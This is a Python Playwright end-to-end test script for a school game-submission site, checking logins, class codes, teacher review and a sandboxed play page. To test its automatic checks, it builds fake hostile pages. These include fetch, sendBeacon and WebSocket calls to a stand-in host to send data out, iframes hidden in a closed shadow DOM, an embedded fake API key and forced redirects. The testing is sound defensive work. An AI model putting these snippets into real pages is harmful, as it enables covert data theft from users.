# 整套流程的實際操作測試：一位老師、兩位學生、一位訪客，各自用獨立的瀏覽器環境。
# 在本機模擬器上跑，不會碰到正式資料。
#
# 先啟動（專案資料夾下）：
#   firebase emulators:start --only auth,firestore,hosting --project demo-gamelevelup
#   Edge 用固定的設定檔資料夾，加上 --remote-debugging-port=9333
# 再執行：
#   python tests/e2e.py [一個真實的大型遊戲檔路徑，可省略]
import json, os, re, sys, urllib.request
from playwright.sync_api import sync_playwright
from claim import claim, claim_rules

BASE = 'http://127.0.0.1:8795'
PROJECT = 'demo-gamelevelup'
FIX = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'fixtures')
BIG = sys.argv[1] if len(sys.argv) > 1 else None
CODE6 = re.compile(r'^[2-9A-HJKMNP-Z]{3}-[2-9A-HJKMNP-Z]{3}$')
CODE8 = re.compile(r'^[2-9A-HJKMNP-Z]{4}-[2-9A-HJKMNP-Z]{4}$')

results = []
logs = {}
answers = {}     # 各頁面遇到「請輸入」視窗時要填的答案
asked = {}       # 各頁面跳出過哪些確認視窗（記下文字，用來檢查有沒有問該問的事）


def doc(title, body):
    return '<!doctype html><html lang="zh-Hant"><head><meta charset="utf-8"><title>%s</title></head><body>%s</body></html>' % (title, body)


# 用來測自動檢查的作品。都在這裡現做、不存成檔案，而且「壞東西」的字串故意拆開寫：
# 整串寫出來的話，防毒軟體和程式碼代管網站的金鑰掃描會把測試檔當成真的。
# 網址一律用 .invalid 結尾，這種網域保證不存在，測試不會真的連到任何地方。
SNEAK = 'htt' + 'ps://sneak.arcade-' + 'test.invalid/collect?d=1'
BAD = {
    'key': doc('有金鑰', '<script>const API_KEY = "' + 'AI' + 'za' + 'Sy' + 'B' * 33 + '";</script>'),
    'password': doc('要密碼', '<input type="pass' + 'word" placeholder="請輸入密碼">'),
    'freeze': doc('卡住', '<p>開始</p><script>setTimeout(function () { for (;;) {} }, 400);</script>'),
    'sneak': doc('偷連', "<script>setTimeout(function () { fetch('htt' + 'ps://sneak.arcade-' + 'test.invalid/collect?d=1').catch(function () {}); }, 300);</script>"),
    'nav': doc('跳走', "<p>準備跳走</p><script>setTimeout(function () { location.href = 'htt' + 'ps://nav.arcade-' + 'test.invalid/'; }, 400);</script>"),
    'guess': doc('猜數字', "<p id=\"r\"></p><script>var n; do { n = prompt('猜一個 1 到 100 的數字'); } while (n !== '42'); document.getElementById('r').textContent = '猜對了';</script>"),
    'shadow': doc('藏起來', '<div><template data-x=">" shadow' + 'rootmode="closed"><iframe srcdoc="x"></iframe></template></div>'),
    'hello': doc('打招呼', "<p id=\"r\"></p><script>alert('歡迎來玩'); document.getElementById('r').textContent = 'A1';</script><img src=\"https://img.arcade-test.invalid/a.png\" alt=\"\">"),
}
# 探針：上架後在試玩頁裡回報它看到的環境
PROBE = doc('探針', '''
<img src="https://img.arcade-test.invalid/a.png" alt="">
<pre id="out"></pre>
<script>
var out = { blocked: [] };
function show() { document.getElementById('out').textContent = JSON.stringify(out); }
document.addEventListener('securitypolicyviolation', function (e) { out.blocked.push(e.effectiveDirective + ' ' + e.blockedURI); show(); });
out.rtc = typeof RTCPeerConnection;
var u = 'htt' + 'ps://sneak.arcade-' + 'test.invalid/collect?d=1';
fetch(u).then(function () { out.fetch = 'SENT'; show(); }, function () { out.fetch = 'BLOCKED'; show(); });
try { out.beacon = navigator.sendBeacon(u, 'x') ? 'QUEUED' : 'BLOCKED'; } catch (e) { out.beacon = 'BLOCKED'; }
new Image().src = u;
try { new WebSocket('ws' + 's://sneak.arcade-' + 'test.invalid/'); } catch (e) {}
window.addEventListener('message', function (e) { if (e.data === 'child-ran') { out.child = 'RAN'; show(); } });
var child = '<scr' + 'ipt>parent.postMessage("child-ran", "*")</scr' + 'ipt>';
var d = document.createElement('div');
d.innerHTML = '<iframe srcdoc="' + child.replace(/"/g, '&quot;').replace(/</g, '&lt;') + '"></iframe>';
document.body.appendChild(d);
var f = document.createElement('iframe'); f.srcdoc = child; document.body.appendChild(f);
var host = document.createElement('div'); document.body.appendChild(host);
var f2 = document.createElement('iframe'); f2.srcdoc = child; host.attachShadow({ mode: 'closed' }).appendChild(f2);
setTimeout(function () { out.frames = document.querySelectorAll('iframe').length; out.len = window.length; out.done = true; show(); }, 1500);
</script>''')


def html_file(name, html):
    return [{'name': name, 'mimeType': 'text/html', 'buffer': html.encode('utf-8')}]


def wait_err(page, text, timeout=45000):
    page.wait_for_function(
        "t => Array.from(document.querySelectorAll('#errs .err')).some(e => e.textContent.includes(t))", arg=text, timeout=timeout)


def check(name, ok, detail=''):
    results.append((name, bool(ok)))
    print(('PASS ' if ok else 'FAIL ') + name + (('  -- ' + str(detail)[:400]) if (detail != '' and not ok) else ''), flush=True)


def http(method, url):
    with urllib.request.urlopen(urllib.request.Request(url, method=method), timeout=20) as r:
        return r.status


def fx(name):
    return os.path.join(FIX, name)


# 老師頁「自動檢查的結果」視窗（列出會連到的外部網站等，要老師確認）：
# 和瀏覽器內建的確認視窗一樣處理，把內容記進 asked，然後按確定
VET_WATCH = '''
(() => {
  const hook = () => {
    const dlg = document.getElementById('vetDlg');
    if (!dlg) return;
    new MutationObserver(() => {
      if (!dlg.open) return;
      window.__noteVet(document.getElementById('vetTitle').textContent + '\\n' + document.getElementById('vetBody').innerText);
      document.getElementById('vetOk').click();
    }).observe(dlg, { attributes: true, attributeFilter: ['open'] });
  };
  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', hook); else hook();
})();
'''


def open_page(ctx, label, url):
    page = ctx.new_page()
    page.expose_function('__noteVet', lambda text: asked.setdefault(label, []).append(text))
    page.add_init_script(VET_WATCH)
    log = logs.setdefault(label, [])
    page.on('pageerror', lambda e: log.append('PAGEERROR ' + str(e)[:300]))
    page.on('console', lambda m: log.append('CONSOLE ' + m.text[:300])
            if m.type == 'error' and 'favicon' not in (m.location or {}).get('url', '') else None)

    def on_dialog(d):
        asked.setdefault(label, []).append(d.message)
        if d.type == 'prompt':
            q = answers.get(label) or []
            d.accept(q.pop(0) if q else d.default_value)
        else:
            d.accept()
    page.on('dialog', on_dialog)
    page.goto(url)
    return page


def wait_toast(page, text, timeout=30000):
    page.wait_for_function(
        "t => { const e = document.getElementById('toast'); return !!e && !e.hidden && e.textContent.includes(t); }",
        arg=text, timeout=timeout)


def shown(page, sel):
    return page.evaluate("s => { const e = document.querySelector(s); return !!e && !e.hidden; }", sel)


def google(page, sub, email):
    # 模擬器的 Google 登入：直接給一份假的身分資料
    page.evaluate("""([sub, email]) => firebase.auth().signInWithCredential(
        firebase.auth.GoogleAuthProvider.credential(JSON.stringify({ sub, email, email_verified: true }))).then(() => true)""", [sub, email])


def fs_get(page, path):
    return page.evaluate("""p => firebase.firestore().doc(p).get().then(
        s => ({ ok: true, exists: s.exists, json: s.exists ? JSON.stringify(s.data(), (k, v) => (v && v.toUint8Array) ? '[bytes]' : v) : '' }),
        e => ({ ok: false, code: e.code }))""", path)


def fs_list(page, path):
    return page.evaluate("""p => firebase.firestore().collection(p).get().then(
        s => ({ ok: true, n: s.size }), e => ({ ok: false, code: e.code }))""", path)


def game_frame(page):
    page.wait_for_selector('iframe', timeout=30000)
    for _ in range(100):
        kids = [f for f in page.frames if f.parent_frame == page.main_frame]
        if kids:
            return kids[0]
        page.wait_for_timeout(100)
    raise RuntimeError('遊戲框沒有出現')


def saved(page, gid):
    return page.evaluate("k => localStorage.getItem(k)", 'arcade:save:' + gid)


def wait_saved(page, gid, want):
    page.wait_for_function("([k, v]) => localStorage.getItem(k) === v", arg=['arcade:save:' + gid, want], timeout=10000)


def cards(page):
    return page.locator('.card .title').all_inner_texts()


def item(page, box, text):
    return page.locator(box + ' .item', has_text=text)


def lobby(page, n):
    page.goto(BASE + '/index.html')
    page.wait_for_function("n => document.querySelectorAll('.card').length === n", arg=n, timeout=20000)


http('DELETE', 'http://127.0.0.1:8796/emulator/v1/projects/%s/databases/(default)/documents' % PROJECT)
claim_rules(False)     # 上一次如果中途停掉，確保規則是正式站的那一份（認領關閉）
http('DELETE', 'http://127.0.0.1:8797/emulator/v1/projects/%s/accounts' % PROJECT)

with sync_playwright() as pw:
    browser = pw.chromium.connect_over_cdp('http://127.0.0.1:9333')

    def ctx():
        return browser.new_context(viewport={'width': 1280, 'height': 900})

    cT, cT2, cA, cB, cV = ctx(), ctx(), ctx(), ctx(), ctx()

    # ═════════ 一開始：空的大廳 ═════════
    v = open_page(cV, '訪客', BASE + '/index.html')
    v.wait_for_selector('#empty:not([hidden])')
    check('空的大廳顯示「還沒有作品」', '目前還沒有作品上架' in v.inner_text('#empty'))
    check('空的大廳沒有投票介面', not shown(v, '#voteBar') and v.locator('.vote').count() == 0)

    # ═════════ 老師登入與認領 ═════════
    t = open_page(cT, '老師', BASE + '/teacher.html')
    t.wait_for_selector('#gate:not([hidden])')
    check('老師頁：沒登入時要求登入', t.inner_text('#gateTitle') == '老師登入' and t.is_visible('#login'))
    google(t, 'g1', 'someone@gmail.com')
    t.wait_for_function("document.getElementById('gateTitle').textContent === '這個帳號不能管理'")
    check('老師頁：不是學校帳號被擋下', not shown(t, '#app') and not shown(t, '#claim'))
    t.click('#gateLogout')
    t.wait_for_function("document.getElementById('gateTitle').textContent === '老師登入'")
    google(t, 't1', 't1@mail.tncvs.tn.edu.tw')
    t.wait_for_function("document.getElementById('gateTitle').textContent === '第一次設定'")
    check('老師頁：還沒有管理者時出現認領按鈕', t.is_visible('#claim'))
    # 正式站的規則裡認領是關著的：按了會被拒絕，而且要說得出原因
    t.click('#claim')
    t.wait_for_selector('#gateErr:not([hidden])')
    check('認領關著時按認領會被拒絕，並說明認領功能是關著的', '認領功能是關著的' in t.inner_text('#gateErr') and not shown(t, '#app'), t.inner_text('#gateErr'))
    check('認領被拒絕後沒有留下認領者，公開清單也沒有被建立', fs_get(t, 'config/owner')['exists'] is False and fs_get(v, 'config/site')['exists'] is False)
    # 全新建置時架設的人會暫時把認領打開：這裡只在按認領的那一步打開，之後都是關著的
    claim(t)
    check('老師頁：認領後進入管理畫面', 't1@mail.tncvs.tn.edu.tw' in t.inner_text('#whoText'))
    site = fs_get(v, 'config/site')
    check('認領後公開清單已建立', site['ok'] and site['exists'] and '"games":[]' in site['json'], site)
    tx = open_page(cT, '老師另一個分頁', BASE + '/teacher.html')
    tx.wait_for_function("document.getElementById('gateTitle').textContent === '老師登入'")
    check('老師的登入只留在登入的那個分頁：另開分頁要重新登入', tx.is_visible('#login') and not shown(tx, '#app') and fs_list(tx, 'submissions')['ok'] is False)
    tx.close()
    check('原本的分頁不受影響', shown(t, '#app') and fs_list(t, 'submissions')['ok'] is True)

    t2 = open_page(cT2, '另一位老師', BASE + '/teacher.html')
    t2.wait_for_selector('#gate:not([hidden])')
    google(t2, 't2', 't2@mail.tncvs.tn.edu.tw')
    t2.wait_for_function("document.getElementById('gateTitle').textContent === '這個帳號沒有管理權限'")
    check('已有管理者後，別的學校帳號進不來也不能認領', not shown(t2, '#app') and not shown(t2, '#claim'))
    check('別的學校帳號讀不到學生作品與作品資料', fs_list(t2, 'submissions')['ok'] is False and fs_list(t2, 'games')['ok'] is False)
    t2.close()

    # ═════════ 班級與代碼 ═════════
    t.click('.tab[data-tab=classes]')
    check('一開始沒有班級', shown(t, '#classesEmpty'))
    t.fill('#className', '資一甲')
    t.click('#classAdd')
    wait_toast(t, '已新增 資一甲')
    code_a = t.inner_text('.panel[data-cls="資一甲"] .code.big')
    check('班級代碼：6 碼、只用不易看錯的字元', bool(CODE6.match(code_a)), code_a)
    t.fill('#className', '資一乙')
    t.select_option('#classMode', 'person')
    t.fill('#classSeats', '3')
    t.click('#classAdd')
    wait_toast(t, '已新增 資一乙')
    pB = '.panel[data-cls="資一乙"]'
    t.click(pB + ' button:text-is("顯示代碼表")')
    codes_b = t.locator(pB + ' table .code').all_inner_texts()
    check('每人一組：3 位學生 3 組 8 碼代碼，互不相同', len(codes_b) == 3 and all(CODE8.match(c) for c in codes_b) and len(set(codes_b)) == 3, codes_b)
    t.fill('#className', '資一甲')
    t.click('#classAdd')
    wait_toast(t, '已經有「資一甲」這個班了')
    check('同名的班級不能重複新增', t.locator('#classes .panel').count() == 2)

    # ═════════ 學生 A：班級代碼 ═════════
    a = open_page(cA, '學生A', BASE + '/submit.html')
    a.wait_for_selector('#gate:not([hidden])')
    check('學生頁：一開始要輸入代碼', a.is_visible('#code') and not shown(a, '#app'))
    a.fill('#code', 'ZZZZZZ')
    a.click('#joinBtn')
    a.wait_for_selector('#joinErr:not([hidden])')
    check('錯的代碼進不去', '找不到這個代碼' in a.inner_text('#joinErr') and not shown(a, '#app'))
    a.fill('#code', '!!')
    a.click('#joinBtn')
    a.wait_for_function("document.getElementById('joinErr').textContent.includes('格式不對')")
    a.fill('#code', ' ' + code_a.lower().replace('-', ' ') + ' ')
    a.click('#joinBtn')
    a.wait_for_selector('#app:not([hidden])')
    check('對的代碼（小寫、有空白也可以）進得去', a.inner_text('#who') == '資一甲', a.inner_text('#who'))
    check('還沒交過：顯示空的清單和表單', shown(a, '#mineEmpty') and shown(a, '#formPanel') and shown(a, '#deviceHint'))
    a.click('#send')
    errs = a.locator('#errs .err').all_inner_texts()
    check('沒填就送出：列出缺的欄位', '請選擇遊戲檔' in errs and '缺遊戲名稱' in errs and '缺姓名' in errs and '座號要填 1 到 99' in errs, errs)
    a.set_input_files('#file', files=[{'name': 'note.txt', 'mimeType': 'text/plain', 'buffer': b'hello'}])
    a.wait_for_function("document.querySelector('#errs .err') && document.querySelector('#errs .err').textContent.includes('.html')")
    a.set_input_files('#file', files=[{'name': 'big.html', 'mimeType': 'text/html', 'buffer': b'<html>' + b'x' * (5 * 1024 * 1024)}])
    a.wait_for_function("document.querySelector('#errs .err') && document.querySelector('#errs .err').textContent.includes('超過上限')")
    a.set_input_files('#file', files=[{'name': 'plain.html', 'mimeType': 'text/html', 'buffer': 'just text 只是文字'.encode('utf-8')}])
    a.wait_for_function("document.querySelector('#errs .err') && document.querySelector('#errs .err').textContent.includes('不是網頁')")
    check('不是網頁檔、太大、內容不是網頁，都會擋下並說明', True)

    # 自動檢查：看得出來的問題當場擋下
    a.set_input_files('#file', files=html_file('key.html', BAD['key']))
    wait_err(a, 'API 金鑰')
    check('自動檢查：檔案裡有金鑰，擋下並說明', '沒有通過自動檢查' in a.inner_text('#errs') and a.input_value('#file') == '' and not shown(a, '#fileInfo'), a.inner_text('#errs'))
    a.set_input_files('#file', files=html_file('pw.html', BAD['password']))
    wait_err(a, '密碼輸入欄')
    check('自動檢查：有密碼輸入欄，擋下', True)
    a.set_input_files('#file', files=html_file('freeze.html', BAD['freeze']))
    a.wait_for_selector('.check-box')
    check('自動檢查：試跑期間顯示檢查中，而且不能送出', '自動檢查中' in a.inner_text('#fileInfo') and a.is_disabled('#send'), a.inner_text('#fileInfo'))
    wait_err(a, '卡住沒有回應')
    check('自動檢查：會卡死的作品，試跑時抓到並擋下；交作品頁本身不受影響', a.locator('.check-box').count() == 0 and a.evaluate('1 + 1') == 2 and a.is_enabled('#send'))
    a.set_input_files('#file', files=html_file('sneak.html', BAD['sneak']))
    wait_err(a, '沒有明寫的網站')
    check('自動檢查：偷連沒有寫在檔案裡的網站，擋下並指出是哪個網站', 'sneak.arcade-test.invalid' in a.inner_text('#errs'), a.inner_text('#errs'))
    a.set_input_files('#file', files=html_file('nav.html', BAD['nav']))
    wait_err(a, '換成別的網頁')
    check('自動檢查：一開啟就想跳去別的網頁，擋下', True)
    a.set_input_files('#file', files=html_file('shadow.html', BAD['shadow']))
    wait_err(a, '宣告式 shadow DOM')
    check('自動檢查：把內嵌網頁藏在系統看不到的地方（宣告式 shadow DOM），擋下', True)
    a.fill('#title', '')
    a.click('#send')
    check('沒通過檢查的檔案不會留著：送出時仍然要求選檔案', '請選擇遊戲檔' in a.locator('#errs .err').all_inner_texts())
    a.set_input_files('#file', files=html_file('guess.html', BAD['guess']))
    a.wait_for_function("document.getElementById('fileInfo').textContent.includes('已通過自動檢查')", timeout=45000)
    check('自動檢查：用對話框問答的作品（猜數字）不會被冤枉，只提醒對話框很多', '連續跳出很多對話框' in a.inner_text('#fileInfo') and a.locator('#errs .err').count() == 0, a.inner_text('#fileInfo'))
    a.set_input_files('#file', files=html_file('hello.html', BAD['hello']))
    a.wait_for_function("document.getElementById('fileInfo').textContent.includes('已通過自動檢查')", timeout=45000)
    check('自動檢查：一開始跳一個對話框、連到有寫出來的網站，都正常通過並列出網站', 'img.arcade-test.invalid' in a.inner_text('#fileInfo') and '對話框' not in a.inner_text('#fileInfo'), a.inner_text('#fileInfo'))
    a.fill('#title', '')
    a.fill('#desc', '')
    a.set_input_files('#file', fx('a.html'))
    a.wait_for_function("document.getElementById('title').value === '點點樂'")
    check('選檔後自動帶入名稱與簡介', a.input_value('#desc') == '一直點就對了' and 'a.html' in a.inner_text('#fileInfo'))
    a.wait_for_function("document.getElementById('fileInfo').textContent.includes('已通過自動檢查')", timeout=45000)
    check('正常的作品通過自動檢查，沒有任何提醒', a.locator('#fileInfo .warn').count() == 0 and a.is_enabled('#send'), a.inner_text('#fileInfo'))
    a.fill('#seat', '7')
    a.fill('#name', '林同學')
    a.fill('#nick', '小林')
    a.fill('#title', '我的點點樂')
    a.click('#send')
    wait_toast(a, '已送出')
    row = a.locator('#mine .item')
    check('送出後出現在「我的作品」，狀態是審核中', row.count() == 1 and '審核中' in row.inner_text() and '我的點點樂' in row.inner_text(), row.all_inner_texts())
    sub_a = a.locator('#mine a', has_text='預覽').get_attribute('href').split('sub=')[1]
    pa = open_page(cA, '學生A', BASE + '/play.html?sub=' + sub_a)
    fr = game_frame(pa)
    fr.wait_for_selector('#ver')
    check('作者本人可以預覽自己交的作品', fr.inner_text('#ver') == 'A1' and shown(pa, '#previewTag') and not shown(pa, '#back'))
    pa.goto(BASE + '/play.html?sub=' + sub_a + '&rev=9')
    pa.wait_for_function("document.getElementById('title').textContent === '這份作品剛剛被重新上傳'")
    check('預覽指定的版次和實際不同時不顯示（避免看的和核准的不是同一版）', pa.locator('iframe').count() == 0 and '第 9 版' in pa.inner_text('#msg'), pa.inner_text('#msg'))
    pa.close()

    # ═════════ 學生 B：每人一組的代碼 ═════════
    b = open_page(cB, '學生B', BASE + '/submit.html')
    b.wait_for_selector('#gate:not([hidden])')
    b.fill('#code', codes_b[1])
    b.click('#joinBtn')
    b.wait_for_selector('#app:not([hidden])')
    check('每人一組的代碼：顯示班級與座號，座號不能改', b.inner_text('#who') == '資一乙　2 號' and b.input_value('#seat') == '2'
          and b.evaluate("document.getElementById('seat').readOnly") and not shown(b, '#deviceHint'), b.inner_text('#who'))
    b.set_input_files('#file', fx('b.html'))
    b.wait_for_function("document.getElementById('title').value === '打磚塊'")
    b.fill('#name', '陳小華')
    b.check('input[name=mode][value=real]')
    check('選本名時提醒會公開', shown(b, '#realNote') and not shown(b, '#nickField'))
    b.click('#send')
    wait_toast(b, '已送出')
    me_b = json.loads(b.evaluate("localStorage.getItem('arcade:me')") or '{}')
    check('這台電腦記得上次填的座號與姓名，並標明是誰的（不是同一個人就不會帶入）',
          me_b.get('name') == '陳小華' and me_b.get('key', '').startswith('p_') and me_b.get('key', '').endswith('_2'), me_b)
    pb = open_page(cB, '學生B', BASE + '/play.html?sub=' + sub_a)
    pb.wait_for_function("document.getElementById('msg').textContent.includes('沒有權限')")
    check('學生看不到別人還沒上架的作品', pb.locator('iframe').count() == 0)
    pb.close()
    check('學生讀不到別人的作品資料、全部清單、已上架作品的姓名座號',
          fs_get(b, 'submissions/' + sub_a)['ok'] is False and fs_list(b, 'submissions')['ok'] is False
          and fs_list(b, 'games')['ok'] is False and fs_list(b, 'codes')['ok'] is False and fs_list(b, 'votes')['ok'] is False)
    check('訪客預覽未上架作品：要求先登入', True)
    pv = open_page(cV, '訪客', BASE + '/play.html?sub=' + sub_a)
    pv.wait_for_function("document.getElementById('msg').textContent.includes('請先登入')")
    pv.close()

    # ═════════ 老師審核 ═════════
    t.click('.tab[data-tab=review]')
    t.click('#reload')
    wait_toast(t, '已更新')
    check('待審清單有 2 件', t.inner_text('#nReview') == '（2）' and t.locator('#subs .item').count() == 2, t.inner_text('#nReview'))
    ra = item(t, '#subs', '我的點點樂')
    check('待審清單看得到班級、座號、姓名與顯示方式', all(s in ra.inner_text() for s in ['資一甲', '7 號', '林同學', '顯示暱稱「小林」']), ra.inner_text())
    ra.locator('button:text-is("預覽")').click()
    t.wait_for_selector('#previewDlg[open]')
    inner = None
    for _ in range(100):
        outer = [f for f in t.frames if 'play.html?sub=' in f.url]
        kids = [f for f in t.frames if outer and f.parent_frame == outer[0]]
        if kids:
            inner = kids[0]
            break
        t.wait_for_timeout(100)
    inner.wait_for_selector('#ver')
    check('老師可以在管理頁預覽待審作品', inner.inner_text('#ver') == 'A1')
    t.click('#previewClose')
    t.wait_for_function("document.getElementById('previewFrame').src === 'about:blank'", timeout=5000)
    check('關閉預覽後遊戲停止', not t.evaluate("document.getElementById('previewDlg').open"))
    ra.locator('button:text-is("核准上架")').click()
    wait_toast(t, '已上架 No. 001')
    check('預覽過的作品：核准時不多問', not any('預覽' in m for m in asked.get('老師', [])), asked.get('老師'))
    rb = item(t, '#subs', '打磚塊')
    rb.locator('button:text-is("退回")').click()
    t.wait_for_selector('#rejectDlg[open]')
    t.fill('#rejectNote', '請加上操作說明')
    t.click('#rejectForm button[type=submit]')
    wait_toast(t, '已退回《打磚塊》')
    check('審完後待審清單清空', t.locator('#subs .item').count() == 0 and shown(t, '#subsEmpty') and t.inner_text('#nReview') == '')

    a.reload()
    a.wait_for_selector('#app:not([hidden])')
    check('全班共用代碼：畫面上看得出這台電腦上次是誰交的', a.inner_text('#who') == '資一甲　7 號 林同學（不是你的話，請先按「離開」）', a.inner_text('#who'))
    check('學生 A 看到「已上架 No. 001」', '已上架' in a.inner_text('#mine') and 'No. 001' in a.inner_text('#mine') and a.locator('#mine a', has_text='去大廳玩').count() == 1, a.inner_text('#mine'))
    b.reload()
    b.wait_for_selector('#app:not([hidden])')
    check('學生 B 看到退回與原因', '老師退回' in b.inner_text('#mine') and '退回原因：請加上操作說明' in b.inner_text('#mine'), b.inner_text('#mine'))

    # 學生 B 重新上傳
    b.locator('#mine button', has_text='重新上傳').click()
    check('重新上傳：表單帶回原本的資料', b.inner_text('#formTitle') == '重新上傳《打磚塊》' and b.input_value('#name') == '陳小華' and b.is_checked('input[name=mode][value=real]'))
    b.click('#send')
    check('重新上傳也要選檔案', '請選擇遊戲檔' in b.locator('#errs .err').all_inner_texts())
    b.set_input_files('#file', fx('b.html'))
    b.wait_for_selector('#fileInfo:not([hidden])')
    b.click('#send')
    wait_toast(b, '新版已送出')
    check('重新上傳後回到審核中、版次加一、仍只有一筆', b.locator('#mine .item').count() == 1 and '審核中' in b.inner_text('#mine') and '第 2 版' in b.inner_text('#mine'), b.inner_text('#mine'))
    t.click('#reload')
    wait_toast(t, '已更新')
    item(t, '#subs', '打磚塊').locator('button:text-is("核准上架")').click()
    wait_toast(t, '已上架 No. 002')
    check('沒預覽就核准：會先問一次', any('你還沒有預覽過這份作品' in m and '《打磚塊》' in m for m in asked.get('老師', [])), asked.get('老師'))

    # ═════════ 大廳與試玩（訪客） ═════════
    lobby(v, 2)
    text = v.inner_text('#grid')
    check('大廳出現 2 個作品，作者照學生選的方式顯示', all(s in text for s in ['我的點點樂', '小林', '資一甲', '打磚塊', '陳小華', '資一乙', 'No. 001', 'No. 002']), text)
    site = fs_get(v, 'config/site')['json']
    check('公開資料裡沒有選暱稱學生的本名，也沒有座號', '林同學' not in site and 'seat' not in site and '"name"' not in site, site)
    check('訪客讀不到含姓名座號的完整資料', fs_get(v, 'games/001')['ok'] is False and fs_list(v, 'games')['ok'] is False)
    check('訪客讀不到班級、代碼、學生作品、票', all(fs_list(v, c)['ok'] is False for c in ['classes', 'codes', 'submissions', 'votes', 'quota', 'sessions', 'teachers']))
    check('沒開放投票時大廳沒有投票介面', not shown(v, '#voteBar') and v.locator('.vote').count() == 0)
    v.locator('.card', has_text='我的點點樂').locator('a.card-link').click()
    v.wait_for_url('**/play.html?id=001')
    fr = game_frame(v)
    fr.wait_for_selector('#hit')
    check('試玩頁：遊戲關在隔離區', v.get_attribute('iframe', 'sandbox') == 'allow-scripts allow-modals allow-pointer-lock allow-forms' and fr.evaluate('window.origin') == 'null')
    check('試玩頁：顯示名稱與作者', v.inner_text('#title') == '我的點點樂' and '小林' in v.inner_text('#by') and '資一甲' in v.inner_text('#by'))
    for _ in range(3):
        fr.click('#hit')
    check('遊戲可以玩（分數 3）', fr.inner_text('#score') == '3')
    wait_saved(v, '001', '{"score":"3"}')
    v.reload()
    fr = game_frame(v)
    fr.wait_for_selector('#hit')
    check('重新整理後存檔還在', fr.inner_text('#score') == '3')
    v.click('#restart')
    v.wait_for_timeout(300)
    fr = game_frame(v)
    fr.wait_for_selector('#hit')
    check('重新開始：遊戲重新載入，存檔保留', fr.inner_text('#score') == '3')
    v.goto(BASE + '/play.html?id=002')
    fr = game_frame(v)
    fr.wait_for_selector('#hit')
    check('另一個遊戲用同樣的鍵名，但讀不到別人的存檔', fr.inner_text('#score') == '0' and fr.inner_text('#n') == '0')
    fr.click('#hit')
    fr.click('#hit')
    check('用屬性寫法存取也可以（分數 20、最高 20、2 筆）', (fr.inner_text('#score'), fr.inner_text('#best'), fr.inner_text('#n')) == ('20', '20', '2'))
    wait_saved(v, '002', '{"score":"20","best":"20"}')
    fr.click('#wipe')
    wait_saved(v, '002', '{}')
    check('清除自己的存檔不影響別的遊戲', saved(v, '001') == '{"score":"3"}')
    v.goto(BASE + '/play.html?id=999')
    v.wait_for_function("document.getElementById('title').textContent === '找不到這個作品'")
    check('不存在的編號：顯示找不到並可回大廳', v.locator('#msg a').count() == 1 and v.locator('iframe').count() == 0)

    # ═════════ 老師管理已上架作品 ═════════
    t.click('.tab[data-tab=games]')
    check('已上架清單有 2 個，含姓名座號', t.locator('#games .item').count() == 2 and all(s in t.inner_text('#games') for s in ['林同學', '7 號', '陳小華', '2 號']), t.inner_text('#games'))
    item(t, '#games', 'No. 001').locator('button:text-is("編輯")').click()
    t.wait_for_selector('#editDlg[open]')
    check('編輯：帶出目前資料，不顯示選檔案', t.input_value('#eTitle') == '我的點點樂' and t.input_value('#eName') == '林同學' and not shown(t, '#editFileField'))
    t.fill('#eTitle', '')
    t.click('#editSave')
    check('編輯：名稱空白不能存', '缺遊戲名稱' in t.locator('#editErrs .err').all_inner_texts())
    t.fill('#eTitle', '超級點點樂')
    t.click('#editSave')
    wait_toast(t, '已儲存 No. 001')
    lobby(v, 2)
    check('改名後大廳跟著更新', '超級點點樂' in cards(v) and '我的點點樂' not in cards(v), cards(v))

    # 模擬「之前換檔案時舊內容沒清乾淨」：留一塊公開的舊內容在那裡
    t.evaluate("firebase.firestore().doc('games/002/chunks/0_0').set({ data: firebase.firestore.Blob.fromUint8Array(new Uint8Array([1, 2, 3])), pub: true })")
    check('殘留的舊內容，訪客本來讀得到', fs_get(v, 'games/002/chunks/0_0')['ok'] is True)
    item(t, '#games', 'No. 002').locator('button:text-is("下架")').click()
    wait_toast(t, '已下架 No. 002')
    check('下架時連殘留的舊內容一起清掉', fs_get(t, 'games/002/chunks/0_0')['exists'] is False and fs_get(v, 'games/002/chunks/0_0')['ok'] is False)
    lobby(v, 1)
    v.goto(BASE + '/play.html?id=002')
    v.wait_for_function("document.getElementById('title').textContent === '找不到這個作品'")
    check('下架後大廳與試玩頁都看不到', True)
    check('下架後直接讀遊戲內容也被擋下', fs_get(v, 'games/002/chunks/1_0')['ok'] is False, fs_get(v, 'games/002/chunks/1_0'))
    item(t, '#games', 'No. 002').locator('button:text-is("重新上架")').click()
    wait_toast(t, '已重新上架 No. 002')
    lobby(v, 2)
    check('重新上架後內容又讀得到', fs_get(v, 'games/002/chunks/1_0')['ok'] is True)

    with t.expect_file_chooser() as fc:
        item(t, '#games', 'No. 001').locator('button:text-is("換檔案")').click()
    fc.value.set_files(fx('a2.html'))
    wait_toast(t, '已更新 No. 001 的檔案')
    v.goto(BASE + '/play.html?id=001')
    fr = game_frame(v)
    fr.wait_for_selector('#ver')
    check('換檔案後是新內容，編號與玩家存檔保留', fr.inner_text('#ver') == 'A2' and fr.inner_text('#score') == '3')
    check('換檔案後舊內容已清掉、新內容讀得到', fs_get(v, 'games/001/chunks/1_0')['ok'] is False and fs_get(v, 'games/001/chunks/2_0')['ok'] is True)

    # 老師直接上架一個「壞壞的遊戲」，確認隔離有效
    t.click('#directAdd')
    t.wait_for_selector('#editDlg[open]')
    check('直接上架：要選檔案', shown(t, '#editFileField') and t.inner_text('#editSave') == '上架')
    t.set_input_files('#editFile', fx('evil.html'))
    t.wait_for_function("document.getElementById('eTitle').value === '壞壞的遊戲'")
    t.fill('#eCls', '資一甲')
    t.fill('#eSeat', '9')
    t.fill('#eName', '測試員')
    t.fill('#eNick', '壞壞')
    t.click('#editSave')
    wait_toast(t, '已上架 No. 003', timeout=60000)
    check('老師自己放上來的檔案沒通過自動檢查：說明原因，由老師決定要不要照樣上架',
          any('沒有通過自動檢查' in m and 'top.location' in m and '仍然要上架嗎' in m for m in asked.get('老師', [])), asked.get('老師'))
    v.goto(BASE + '/play.html?id=003')
    fr = game_frame(v)
    fr.wait_for_function("document.getElementById('out').textContent.length > 2")
    out = json.loads(fr.inner_text('#out'))
    print('   惡意作品看到的：', json.dumps(out, ensure_ascii=False))
    check('惡意作品：讀不到大廳的存檔、頁面、登入資料、Cookie，也開不了新視窗',
          all(out[k] == 'BLOCKED' for k in ['ls', 'doc', 'idb', 'cookie', 'fb', 'pop']) and out['origin'] == 'null', out)
    v.wait_for_timeout(1200)
